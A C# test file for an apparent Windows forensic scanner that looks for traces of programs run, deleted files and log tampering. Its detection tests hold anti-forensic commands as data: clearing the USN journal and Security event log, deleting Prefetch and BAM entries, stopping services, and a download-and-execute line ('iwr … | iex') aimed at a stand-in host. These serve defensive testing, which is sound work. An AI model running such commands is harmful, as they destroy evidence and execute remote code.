using System.Text;
using HistoryParser.Core.Analysis;
using HistoryParser.Core.Bypass;
using HistoryParser.Core.Collectors;
using HistoryParser.Core.Models;
using HistoryParser.Core.Util;

namespace HistoryParser.Core.Tests;

/// <summary>
/// The quicker readers give what the slower ones gave, memory text keeps a path whole when it has
/// characters that cannot be seen, a path with such characters is listed when something stands for it, and the new
/// records and checks say what they are.
/// </summary>
public class RoundFourTests
{
    // ---- the one-pass search of memory text -------------------------------------------------------------------

    static List<string> Extract(byte[] data, bool fast)
    {
        var found = new List<string>();
        // The quick search is used for the file-name needles themselves; a copy of them goes the old way, one search each.
        if (fast) StringExtractor.Extract(data, 8, found.Add);
        else StringExtractor.Extract(data, 8, found.Add, StringExtractor.FileNeedlesAscii.ToArray(), StringExtractor.FileNeedlesWide.ToArray());
        return found;
    }

    [Fact]
    public void One_pass_search_finds_what_the_search_per_needle_found()
    {
        var random = new Random(20261226);
        string[] plant =
        [
            @"C:\Users\x\Desktop\tool.exe", @"D:\a\b\LIB.DLL", @"C:\mods\thing.jar", "!!javaw.exe!2026/10/20:18:22:13!1!", @"C:\Games\Other.Exe",
            @"E:\x\y\z\loader.Dll", @"C:\p\q.Jar", @"C:\very\long\folder name with spaces\and more\program file.exe",
        ];
        for (int round = 0; round < 40; round++)
        {
            var data = new List<byte>();
            for (int i = 0; i < 60; i++)
            {
                var noise = new byte[random.Next(1, 400)];
                random.NextBytes(noise);
                data.AddRange(noise);
                string text = plant[random.Next(plant.Length)];
                data.AddRange(random.Next(2) == 0 ? Encoding.ASCII.GetBytes(text) : Encoding.Unicode.GetBytes(text));
                data.AddRange(new byte[random.Next(1, 6)]);
            }
            var bytes = data.ToArray();
            var slow = Extract(bytes, fast: false);
            var quick = Extract(bytes, fast: true);
            // Everything the old search found is found, in the same order. The new one may find more: other capitals.
            Assert.Empty(slow.Except(quick));
            Assert.All(quick.Except(slow), s => Assert.Matches(@"(?i)\.(exe|dll|jar)", s));
            Assert.True(slow.Count > 30);
        }
    }

    [Theory]
    [InlineData(@"C:\Users\x\Downloads\Tool.eXe")]
    [InlineData(@"C:\Users\x\Downloads\lib.dLL")]
    [InlineData(@"C:\Users\x\Downloads\mod.JaR")]
    public void A_program_name_is_found_in_any_capitals(string path)
    {
        foreach (var encoding in new[] { Encoding.ASCII, Encoding.Unicode })
        {
            var data = new byte[32].Concat(encoding.GetBytes(path)).Concat(new byte[32]).ToArray();
            Assert.Contains(path, Extract(data, fast: true));
        }
    }

    [Theory]
    [InlineData("C:\\Users\\x\\Desktop\\che\u200Bat\\loader.exe")]   // a space that takes no room
    [InlineData("C:\\Users\\x\\Desktop\\new\u00A0folder\\loader.exe")] // a space that does not break
    [InlineData("C:\\Users\\x\\Desktop\\\u0441lient\\loader.exe")]     // a Cyrillic letter that looks like "c"
    [InlineData("C:\\Users\\x\\Desktop\\a\u2010b\\loader.exe")]        // a hyphen that is not the keyboard's
    public void A_path_with_characters_that_cannot_be_told_apart_or_seen_stays_whole(string path)
    {
        var data = new byte[32].Concat(Encoding.Unicode.GetBytes(path)).Concat(new byte[32]).ToArray();
        Assert.Contains(path, Extract(data, fast: true));
    }

    [Fact]
    public void Text_still_ends_at_a_line_break_and_at_a_character_no_alphabet_has()
    {
        var data = new byte[32].Concat(Encoding.Unicode.GetBytes("first part\u2028C:\\a\\b.exe\uE000tail of it")).Concat(new byte[32]).ToArray();
        Assert.Equal([@"C:\a\b.exe"], Extract(data, fast: true));
    }

    // ---- a path with unusual characters and no file ---------------------------------------------------------------

    [Theory]
    [InlineData(true, false, 1, true)]   // the file is there
    [InlineData(false, true, 1, true)]   // the program is gone, its folder is not
    [InlineData(false, false, 2, true)]  // nothing is there, but the same text was met twice
    [InlineData(false, false, 1, false)] // met once, nothing stands for it: damaged text
    public void An_unusual_path_is_listed_when_something_stands_for_it(bool file, bool folder, int met, bool listed) =>
        Assert.Equal(listed, ProcessMemoryCollector.Keep(file, folder, met));

    [Fact]
    public void The_row_names_the_characters_and_the_reason()
    {
        string note = ProcessMemoryCollector.Unusual("C:\\x\\\u0441lient\u200B.exe", "its folder is there");
        Assert.Contains("U+0441", note);
        Assert.Contains("U+200B", note);
        Assert.Contains("its folder is there", note);
    }

    // ---- rules --------------------------------------------------------------------------------------------------

    [Fact]
    public void A_rule_compiled_for_a_scan_matches_what_the_rule_itself_matches()
    {
        string[] lines =
        [
            "fsutil usn deletejournal /d C:", "echo fsutil usn deletejournal", "cmd /c wevtutil cl Security", "del C:\\Windows\\Prefetch\\*.pf",
            "Get-ChildItem C:\\Windows\\Prefetch", "sc stop sysmain", "Stop-Service -Name DPS -Force", "reg delete HKLM\\SYSTEM\\bam /f", "notepad readme.txt",
            "Set-PSReadLineOption -HistorySaveStyle SaveNothing", "", "   ", "date 01-01-2020",
        ];
        foreach (var rule in KeywordLists.Default().Commands)
            foreach (var line in lines)
            {
                var plain = rule.Regex.Match(line);
                var fast = rule.Fast.Match(line);
                Assert.Equal((plain.Success, plain.Index, plain.Length), (fast.Success, fast.Index, fast.Length));
            }
        Assert.Equal(rule0.Regex.Options | System.Text.RegularExpressions.RegexOptions.Compiled, rule0.Fast.Options);
        Assert.Equal(rule0.Regex.MatchTimeout, rule0.Fast.MatchTimeout);
    }

    static readonly CommandRule rule0 = KeywordLists.Default().Commands[0];

    // ---- the new records ------------------------------------------------------------------------------------------

    [Theory]
    [InlineData(@"""C:\Program Files\App\run.exe""", @"C:\Program Files\App\run.exe")]
    [InlineData("  powershell.exe ", "powershell.exe")]
    [InlineData("", null)]
    [InlineData("a|b.exe", null)]
    public void A_task_action_gives_the_program_it_names(string action, string? program) =>
        Assert.Equal(program, ScheduledTaskCollector.Program(action));

    [Fact]
    public void A_task_action_has_its_variables_filled_in()
    {
        string windows = Environment.GetEnvironmentVariable("windir")!;
        Assert.Equal(Path.Combine(windows, @"system32\defrag.exe"), ScheduledTaskCollector.Program(@"%windir%\system32\defrag.exe"), ignoreCase: true);
    }

    [Fact]
    public void The_new_sources_read_this_PC_without_failing()
    {
        if (Environment.GetEnvironmentVariable("CI") == "true") return;
        var ctx = new ScanContext(new ScanOptions(), PathNormalizer.ForThisMachine(), DateTime.UtcNow, DateTime.UtcNow.AddHours(-3));
        new RegistryRunRecordCollector().Collect(ctx, default);
        new ScheduledTaskCollector().Collect(ctx, default);
        var evidence = ctx.Evidence.ToList();
        // Every record is of one of the new sources, dated, and either a full path or a bare file name.
        Assert.All(evidence, e =>
        {
            Assert.Contains(e.Source, new[] { EvidenceSource.JumpListTime, EvidenceSource.Radar, EvidenceSource.Tracing, EvidenceSource.ScheduledTask });
            Assert.NotNull(e.TimeUtc);
            Assert.True(e.Path.StartsWith(@"?\", StringComparison.Ordinal) || (e.Path.Length > 3 && (e.Path[1] == ':' || e.Path.StartsWith(@"\\", StringComparison.Ordinal))), e.Path);
            Assert.InRange(e.TimeUtc!.Value, new DateTime(2000, 1, 1), DateTime.UtcNow.AddDays(1));
        });
        Assert.All(evidence.Where(e => e.Source is EvidenceSource.Radar or EvidenceSource.Tracing), e => Assert.EndsWith(".exe", e.Path, StringComparison.OrdinalIgnoreCase));
        // Windows has scheduled tasks of its own on every installation, and some have run.
        Assert.Contains(evidence, e => e.Source == EvidenceSource.ScheduledTask);
    }

    [Fact]
    public void A_run_that_is_only_known_to_have_been_going_on_does_not_make_a_rename_impossible()
    {
        // An updater renames a program while it is running. A time that says "it was running then" is not a start time.
        var now = new DateTime(2026, 12, 26, 10, 0, 0, DateTimeKind.Utc);
        var renamed = now.AddHours(-2);
        foreach (var source in new[] { EvidenceSource.JumpListTime, EvidenceSource.Radar, EvidenceSource.Tracing })
        {
            var correlator = new Correlator(now, TimeSpan.FromMinutes(2), [], [], fileExists: _ => false, driveExists: _ => true, lastWriteUtc: _ => null, routine: _ => null);
            var files = correlator.Build(
            [
                new Evidence { Source = source, Kind = EvidenceKind.Execution, Path = @"C:\App\app.exe", TimeUtc = renamed.AddMinutes(30) },
                new Evidence { Source = EvidenceSource.UsnJournal, Kind = EvidenceKind.Renamed, Path = @"C:\App\app.exe", TimeUtc = renamed, Detail = "Renamed to app.exe.old", RelatedPath = @"C:\App\app.exe.old" },
            ]);
            Assert.DoesNotContain(files.SelectMany(f => f.Findings), f => f.Title.StartsWith("Run recorded after", StringComparison.Ordinal));
        }
    }

    // ---- found by the first administrator run -----------------------------------------------------------------------

    static IEnumerable<Evidence> Pf(string pf, string program, DateTime run, params string[] opened) =>
        new[] { new Evidence { Source = EvidenceSource.Prefetch, Kind = EvidenceKind.Execution, Path = program, TimeUtc = run, Origin = pf } }
            .Concat(opened.Select(path => new Evidence
            {
                Source = EvidenceSource.Prefetch, Kind = EvidenceKind.LoadedModule, Path = path, TimeUtc = run,
                Detail = $"Listed in {pf}: loaded by {Path.GetFileName(program).ToUpperInvariant()} during one of its runs (time shown is its latest run)",
            }));

    [Fact]
    public void A_tool_that_opened_the_games_runtime_and_graphics_library_is_not_a_game()
    {
        var at = new DateTime(2026, 12, 25, 5, 0, 0, DateTimeKind.Utc);
        const string jvm = @"C:\Users\p\AppData\Roaming\Launcher\java\jdk-25\bin\server\jvm.dll", lwjgl = @"C:\Users\p\AppData\Roaming\Launcher\natives\lwjgl.dll";
        var evidence = Pf("CHECKER.EXE-85A79534.pf", @"C:\Tools\checker.exe", at, jvm, lwjgl)
            .Concat(Pf("JAVAW.EXE-11111111.pf", @"C:\Users\p\AppData\Roaming\Launcher\java\jdk-25\bin\javaw.exe", at.AddHours(-1), jvm, lwjgl))
            // A launcher with its runtime in a folder of its own is the game too.
            .Concat(Pf("GAME.EXE-22222222.pf", @"D:\Game\Game.exe", at.AddHours(-2), @"D:\Game\runtime\bin\server\jvm.dll", lwjgl))
            // A folder Prefetch could not give does not rule a program out.
            .Concat(Pf("JAVAW.EXE-33333333.pf", @"?\JAVAW.EXE", at.AddHours(-3), jvm, lwjgl));
        var games = Native.SessionTimes.PastGames(evidence).Select(g => g.Path).ToList();
        Assert.DoesNotContain(@"C:\Tools\checker.exe", games);
        Assert.Equal(3, games.Count);
    }

    [Fact]
    public void A_program_another_program_opened_later_keeps_its_own_last_run()
    {
        var ran = new DateTime(2026, 12, 25, 5, 1, 35, DateTimeKind.Utc);
        var prompt = new DateTime(2026, 12, 26, 8, 35, 3, DateTimeKind.Utc);
        Evidence Opened(string path) => new() { Source = EvidenceSource.Prefetch, Kind = EvidenceKind.LoadedModule, Path = path, TimeUtc = prompt, Detail = "Listed in CONSENT.EXE-40419367.pf: loaded by CONSENT.EXE" };
        // Started two days ago; the administrator prompt of today's scan has it in its list.
        Evidence[] program = [new() { Source = EvidenceSource.Prefetch, Kind = EvidenceKind.Execution, Path = @"C:\Users\p\Downloads\tool.exe", TimeUtc = ran }, Opened(@"C:\Users\p\Downloads\tool.exe")];
        Assert.Equal(ran, Correlator.LastRun(program, FileType.Exe));
        // With no start of its own on record, being opened is all there is.
        Assert.Equal(prompt, Correlator.LastRun([Opened(@"C:\Users\p\Downloads\tool.exe")], FileType.Exe));
        // A library or a jar runs when what loads it runs.
        Evidence[] library = [new() { Source = EvidenceSource.Amcache, Kind = EvidenceKind.Execution, Path = @"C:\x\a.dll", TimeUtc = ran }, Opened(@"C:\x\a.dll")];
        Assert.Equal(prompt, Correlator.LastRun(library, FileType.Dll));
        Assert.Equal(prompt, Correlator.LastRun(library, FileType.Jar));
        Assert.Null(Correlator.LastRun([new Evidence { Source = EvidenceSource.ProcessMemory, Kind = EvidenceKind.Presence, Path = @"C:\x\a.exe" }], FileType.Exe));
    }

    [Fact]
    public void A_path_in_capitals_gets_the_spelling_it_has_on_disk()
    {
        var folders = new Dictionary<string, string[]>(StringComparer.OrdinalIgnoreCase)
        {
            [@"C:\"] = ["Users", "Windows"],
            [@"C:\Users\"] = ["Pat"],
            [@"C:\Users\Pat\"] = ["Downloads"],
            [@"C:\Users\Pat\Downloads\"] = ["InjGen (1).exe", "run.log"],
        };
        int listed = 0;
        var spelling = new PathSpelling(f => { listed++; return folders.TryGetValue(f, out var names) ? names : null; });
        // Prefetch's capitals and Amcache's small letters both become the name the file has.
        Assert.Equal(@"C:\Users\Pat\Downloads\InjGen (1).exe", spelling.Real(@"C:\USERS\PAT\DOWNLOADS\INJGEN (1).EXE"));
        Assert.Equal(@"C:\Users\Pat\Downloads\InjGen (1).exe", spelling.Real(@"c:\users\pat\downloads\injgen (1).exe"));
        Assert.Equal(4, listed);   // each folder is listed once
        // A deleted file keeps the record's spelling for the part that is gone, and the real one above it.
        Assert.Equal(@"C:\Users\Pat\Downloads\GONE\TOOL.EXE", spelling.Real(@"C:\USERS\PAT\DOWNLOADS\GONE\TOOL.EXE"));
        // A data stream is found through its file.
        Assert.Equal(@"C:\Users\Pat\Downloads\run.log:S.PS1", spelling.Real(@"C:\USERS\PAT\DOWNLOADS\RUN.LOG:S.PS1"));
        // A spelling with both cases was given by something that knew it, and names with no folder are left alone.
        Assert.Equal(@"C:\USERS\Pat\x.exe", spelling.Real(@"C:\USERS\Pat\x.exe"));
        Assert.Equal(@"?\TOOL.EXE", spelling.Real(@"?\TOOL.EXE"));
        Assert.Equal(@"\\SERVER\SHARE\A.EXE", spelling.Real(@"\\SERVER\SHARE\A.EXE"));
        // Through the normalizer, only when a scan turned it on.
        var paths = new PathNormalizer([], new Dictionary<uint, string>(), new Dictionary<Guid, string>());
        Assert.Equal(@"C:\USERS\PAT\DOWNLOADS\RUN.LOG", paths.Normalize(@"C:\USERS\PAT\DOWNLOADS\RUN.LOG"));
        paths.Spelling = spelling;
        Assert.Equal(@"C:\Users\Pat\Downloads\run.log", paths.Normalize(@"C:\USERS\PAT\DOWNLOADS\RUN.LOG"));
    }

    [Fact]
    public void A_script_logged_in_parts_is_one_script_again()
    {
        var parts = new SortedList<int, string> { [2] = "-Path C:\\x; ", [1] = "Remove-Item ", [3] = "exit" };
        Assert.Equal("Remove-Item -Path C:\\x; exit", ShellHistoryCollector.JoinParts(parts, 3, out string note));
        Assert.Equal(", logged in 3 parts", note);
        // A part the log has lost leaves a mark, so the text on either side is not read as one line.
        var holed = new SortedList<int, string> { [1] = "wevtutil ", [4] = "cl Security" };
        string whole = ShellHistoryCollector.JoinParts(holed, 5, out note);
        Assert.StartsWith("wevtutil \n… [2 parts are no longer in the log] …\ncl Security", whole);
        Assert.DoesNotContain("wevtutil cl", whole);
        Assert.Equal(", logged in 5 parts (3 no longer in the log)", note);
        Assert.Equal("only", ShellHistoryCollector.JoinParts(new SortedList<int, string> { [1] = "only" }, 1, out note));
        Assert.Equal("", note);
    }

    [Fact]
    public void Code_PowerShell_wrote_for_itself_is_told_from_what_was_typed()
    {
        // As PowerShell writes the module around a CIM class: the fixed opening, the functions, the fixed last line.
        const string open = "\n#requires -version 3.0\n\ntry { Microsoft.PowerShell.Core\\Set-StrictMode -Off } catch { }\n\n" +
            "$script:MyModule = $MyInvocation.MyCommand.ScriptBlock.Module\n\n$script:ClassName = 'Root/Microsoft/Windows/TaskScheduler/PS_ScheduledTask'\n" +
            "$script:ObjectModelWrapper = [Microsoft.PowerShell.Cmdletization.Cim.CimCmdletAdapter]\n\n";
        const string body = "function __cmdletization_BindCommonParameters\n{\n    param(\n        $__cmdletization_objectModelWrapper,\n        $myPSBoundParameters\n    )\n}\n";
        const string close = "Microsoft.PowerShell.Core\\Export-ModuleMember -Function 'Get-ScheduledTask' -Alias '*'\n        ";
        Assert.True(ShellHistoryCollector.IsGenerated(open + body + close));
        Assert.False(ShellHistoryCollector.IsGenerated("Get-ScheduledTask | Where-Object State -eq Ready"));
        Assert.False(ShellHistoryCollector.IsGenerated("fsutil usn deletejournal /d C:"));

        // The word alone does not make a command PowerShell's own: anyone can type it after theirs.
        Assert.False(ShellHistoryCollector.IsGenerated("iwr http://example.test/a.ps1 | iex  # $__cmdletization_"));
        Assert.False(ShellHistoryCollector.IsGenerated("#requires -version 3.0\n$__cmdletization_x = 1; iwr http://example.test/a.ps1 | iex"));
        // Nor does the real opening with something else put after the module's last line.
        Assert.False(ShellHistoryCollector.IsGenerated(open + body + close + "\niwr http://example.test/a.ps1 | iex"));

        // Parts the log no longer has cannot be asked: the script is judged by the end that is left.
        Assert.True(ShellHistoryCollector.IsGenerated(body + close, hasStart: false));
        Assert.True(ShellHistoryCollector.IsGenerated(open + body, hasEnd: false));
        Assert.False(ShellHistoryCollector.IsGenerated(body + "iwr http://example.test/a.ps1 | iex", hasStart: false));
    }

    [Fact]
    public void Masking_a_token_does_not_hang_on_a_line_made_to_hang_it()
    {
        var sw = System.Diagnostics.Stopwatch.StartNew();
        string line = "echo session" + new string('=', 400_000) + " --accessToken " + new string(' ', 400_000) + "end";
        Assert.Equal(line, Secrets.Mask(line));
        Assert.True(sw.Elapsed < TimeSpan.FromSeconds(5), $"took {sw.Elapsed.TotalSeconds:N1} s");
        // What it is there for still works, with a space, an equals sign or both between the switch and its value.
        Assert.Equal($"javaw.exe --accessToken {Secrets.Hidden} --version 1.8.9", Secrets.Mask("javaw.exe --accessToken abc.def.ghi --version 1.8.9"));
        Assert.Equal($"javaw.exe --session={Secrets.Hidden}", Secrets.Mask("javaw.exe --session=token:abc:def"));
        Assert.DoesNotContain("token:abc", Secrets.Mask("javaw.exe --session = token:abc:def"));
    }

    [Fact]
    public void A_history_file_whose_date_was_set_back_still_counts_as_written_when_that_was_done()
    {
        string file = Path.Combine(Path.GetTempPath(), $"hp-history-{Guid.NewGuid():N}.txt");
        File.WriteAllText(file, "fsutil usn deletejournal /d C:");
        try
        {
            var before = DateTime.UtcNow.AddMinutes(-1);
            File.SetLastWriteTimeUtc(file, new DateTime(2024, 3, 1, 12, 0, 0, DateTimeKind.Utc));
            Assert.Equal(2024, File.GetLastWriteTimeUtc(file).Year);
            Assert.True(SafeFile.NotWrittenAfterUtc(file) >= before, $"{SafeFile.NotWrittenAfterUtc(file):u}");
        }
        finally { File.Delete(file); }
    }

    [Fact]
    public void A_rule_that_ran_out_of_time_on_a_whole_script_is_tried_again_a_stretch_of_lines_at_a_time()
    {
        var rules = KeywordLists.Default();
        var script = new StringBuilder();
        for (int i = 0; i < 4000; i++) script.Append("Write-Host 'line ").Append(i).Append("'\n");
        int at = script.Length;
        script.Append("fsutil usn deletejournal /d C:\n");
        for (int i = 0; i < 4000; i++) script.Append("Write-Host 'more ").Append(i).Append("'\n");
        string text = script.ToString();
        var whole = rules.Find(text);
        Assert.NotNull(whole);
        var rule = whole!.Value.Rule;
        var late = KeywordLists.FindInStretches(rule, text);
        Assert.NotNull(late);
        // The same place the match on the whole text gives.
        Assert.Equal((whole.Value.Index, whole.Value.Length), (late!.Value.Index, late.Value.Length));
        Assert.InRange(late.Value.Index, at - 2, at + 2);
        Assert.Null(KeywordLists.FindInStretches(rule, text.Replace("deletejournal", "queryjournal")));
    }

    [Fact]
    public void A_file_is_shown_under_its_real_spelling_and_under_the_same_one_every_scan()
    {
        // Gone from the disk: Prefetch's folders got their spelling back, its file name did not. BAM has the name as it was.
        string prefetch = @"C:\Users\player\Desktop\TOOL.EXE", bam = @"C:\Users\player\Desktop\Tool.exe", amcache = @"c:\users\player\desktop\tool.exe";
        Assert.Equal(bam, Correlator.ShownSpelling([prefetch, bam, amcache]));
        Assert.Equal(bam, Correlator.ShownSpelling([amcache, bam, prefetch]));
        // No record has the name in both cases: small letters over capitals, and the better folders of two alike.
        Assert.Equal(@"C:\Users\player\Desktop\tool.exe", Correlator.ShownSpelling([prefetch, amcache, @"C:\Users\player\Desktop\tool.exe"]));
        Assert.Equal(prefetch, Correlator.ShownSpelling([prefetch, @"C:\USERS\PLAYER\DESKTOP\TOOL.EXE"]));
        Assert.Equal("a.exe", Correlator.ShownSpelling(["a.exe"]));
    }

    [Fact]
    public void A_game_whose_file_name_has_a_space_is_still_found()
    {
        var at = new DateTime(2026, 12, 25, 5, 0, 0, DateTimeKind.Utc);
        var games = Native.SessionTimes.PastGames(Pf("JAVAW (1).EXE-B4F69848.pf", @"C:\jre\bin\javaw (1).exe", at, @"C:\jre\bin\server\jvm.dll", @"C:\Users\p\.minecraft\x\lwjgl.dll"));
        Assert.Equal("javaw (1).exe", Assert.Single(games).Program);
    }

    [Fact]
    public void A_deleted_file_is_counted_under_the_highest_folder_that_went_with_it()
    {
        var there = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { @"C:\", @"C:\Users", @"C:\Users\p", @"C:\Users\p\Downloads" };
        // The folder is still there: the file is counted under it.
        Assert.Equal(@"C:\Users\p\Downloads", ArtifactAudit.DeletedFolder(@"C:\Users\p\Downloads\tool.exe", there.Contains));
        // A whole tree was removed: every file in it is counted under the top of what is gone.
        Assert.Equal(@"C:\Users\p\Downloads\pack", ArtifactAudit.DeletedFolder(@"C:\Users\p\Downloads\pack\tool.exe", there.Contains));
        Assert.Equal(@"C:\Users\p\Downloads\pack", ArtifactAudit.DeletedFolder(@"C:\Users\p\Downloads\pack\bin\x64\lib\a.dll", there.Contains));
        // A drive that is not there now (a USB stick taken out) stops at its first folder, never at the drive.
        Assert.Equal(@"E:\stuff", ArtifactAudit.DeletedFolder(@"E:\stuff\bin\a.dll", there.Contains));
    }

    [Theory]
    [InlineData("4 program files were deleted from one folder right before the scan", Severity.Medium, Level.Listed)]
    [InlineData("250 program files were deleted from one folder right before the scan", Severity.Low, Level.Background)]
    public void A_folders_deletion_is_a_lead_like_a_single_files(string title, Severity grade, Level level)
    {
        var boot = new DateTime(2026, 12, 20, 20, 47, 31, DateTimeKind.Utc);
        var f = new Finding { Severity = grade, Category = FindingCategory.Deletion, Title = title, Detail = "", Path = @"C:\Users\p\Downloads\pack", TimeUtc = boot.AddDays(5) };
        Assert.Equal(level, Verdict.Judge(f, boot, boot.AddDays(5).AddMinutes(20)));
    }

    // ---- a list handed to another tool ------------------------------------------------------------------------------

    [Fact]
    public void A_list_of_shown_paths_holds_each_full_path_once_in_the_order_shown()
    {
        string?[] rows =
        [
            @"C:\Users\x\Desktop\a.exe", @"?\nameonly.exe", null, "", @"[Run box] cmd", @"c:\users\x\desktop\A.EXE", @"\\server\share\b.jar",
            @"D:\tools\c.dll", @"\\?\Volume{1}\d.exe", @"C:\Users\x\Desktop\a.exe",
        ];
        Assert.Equal([@"C:\Users\x\Desktop\a.exe", @"\\server\share\b.jar", @"D:\tools\c.dll"], Export.PathList.Of(rows));
        Assert.Equal(3, Export.PathList.Text(rows).Split(Environment.NewLine).Length);
        Assert.Equal("", Export.PathList.Text([@"?\x.exe"]));
    }

    // ---- the Prefetch settings key ----------------------------------------------------------------------------------

    static ScanContext Context(DateTime boot) => new(new ScanOptions(), PathNormalizer.ForThisMachine(), boot.AddDays(2), boot);

    [Fact]
    public void A_settings_key_written_as_Windows_started_is_in_order()
    {
        var boot = new DateTime(2026, 12, 20, 20, 47, 31, DateTimeKind.Utc);
        var ctx = Context(boot);
        SystemStateCollector.CheckPrefetchKeyTime(ctx, boot.AddSeconds(4).AddTicks(720487), 3);
        Assert.Empty(ctx.Findings);
        Assert.Contains(ctx.Checks, c => c.Name == "Prefetch settings key" && c.State == CheckState.Ok);
    }

    [Fact]
    public void A_settings_key_written_later_is_listed()
    {
        var boot = new DateTime(2026, 12, 20, 20, 47, 31, DateTimeKind.Utc);
        var ctx = Context(boot);
        SystemStateCollector.CheckPrefetchKeyTime(ctx, boot.AddHours(30).AddTicks(1234567), 3);
        var finding = Assert.Single(ctx.Findings);
        Assert.Equal("Prefetch settings written after Windows started", finding.Title);
        Assert.Equal(Level.Listed, Verdict.Judge(finding, boot, ctx.NowUtc));
    }

    [Fact]
    public void A_settings_key_older_than_this_start_is_noted_and_not_flagged()
    {
        var boot = new DateTime(2026, 12, 20, 20, 47, 31, DateTimeKind.Utc);
        var ctx = Context(boot);
        SystemStateCollector.CheckPrefetchKeyTime(ctx, boot.AddDays(-3).AddTicks(1234567), 3);
        Assert.Empty(ctx.Findings);
        Assert.Contains(ctx.Checks, c => c.Name == "Prefetch settings key" && c.State == CheckState.Warning);
    }

    [Fact]
    public void A_key_time_on_a_whole_second_is_flagged_whenever_it_is_dated()
    {
        var boot = new DateTime(2026, 12, 20, 20, 47, 31, DateTimeKind.Utc);
        var ctx = Context(boot);
        SystemStateCollector.CheckPrefetchKeyTime(ctx, boot.AddSeconds(4), 3); // looks like the start of Windows, and has no fraction
        var finding = Assert.Single(ctx.Findings);
        Assert.StartsWith("Registry key time was set by a program", finding.Title);
        Assert.Null(finding.TimeUtc); // the time it shows is the one that was put there, so it dates nothing
        Assert.Equal(Level.Flagged, Verdict.Judge(finding, boot, ctx.NowUtc));
        Assert.True(Native.WinApi.IsWholeSecond(boot));
        Assert.False(Native.WinApi.IsWholeSecond(boot.AddTicks(1)));
    }

    [Fact]
    public void A_check_whose_cause_is_older_than_the_period_is_told_from_a_new_one()
    {
        var start = new DateTime(2026, 12, 20, 12, 0, 0, DateTimeKind.Utc);
        IntegrityCheck Check(DateTime? since) => new("Exclusion", @"C:\Tools (folder or file)", CheckState.Bad, "", since);
        Assert.True(Check(start.AddDays(-30)).Before(start));
        Assert.False(Check(start.AddMinutes(5)).Before(start));
        // With no date it is never called old, and with no period nothing is.
        Assert.False(Check(null).Before(start));
        Assert.False(Check(start.AddDays(-30)).Before(null));
    }

    [Fact]
    public void Code_compared_a_stretch_at_a_time_counts_what_the_whole_section_counts()
    {
        // What the running-programs check does to keep its memory small: the same blocks, taken a megabyte at a time.
        const int stretch = 1 << 20;
        var disk = new byte[3 * stretch + 1000];
        new Random(7).NextBytes(disk);
        var memory = (byte[])disk.Clone();
        void Overwrite(int at, int count) { for (int i = at; i < at + count; i++) memory[i] = (byte)~memory[i]; }
        Overwrite(640, 640);                    // inside the first stretch
        Overwrite(stretch - 128, 320);          // across the first boundary
        Overwrite(2 * stretch + 6400, 1280);    // inside the range the loader fills in: not counted
        Overwrite(3 * stretch + 64, 256);       // in the last, shorter stretch
        var skip = (Start: 2 * stretch + 6400, End: 2 * stretch + 6400 + 1280);

        var whole = ProcessImageAudit.ReplacedCode(disk, memory, skip);
        int replaced = 0, firstAt = -1;
        for (int done = 0; done < disk.Length; done += stretch)
        {
            int length = Math.Min(stretch, disk.Length - done);
            var (bytes, first) = ProcessImageAudit.ReplacedCode(disk.AsSpan(done, length), memory.AsSpan(done, length), (skip.Start - done, skip.End - done));
            if (bytes == 0) continue;
            if (firstAt < 0) firstAt = done + first;
            replaced += bytes;
        }
        Assert.Equal(640 + 320 + 256, whole.Bytes);
        Assert.Equal(640, whole.FirstAt);
        Assert.Equal((whole.Bytes, whole.FirstAt), (replaced, firstAt));
    }
}
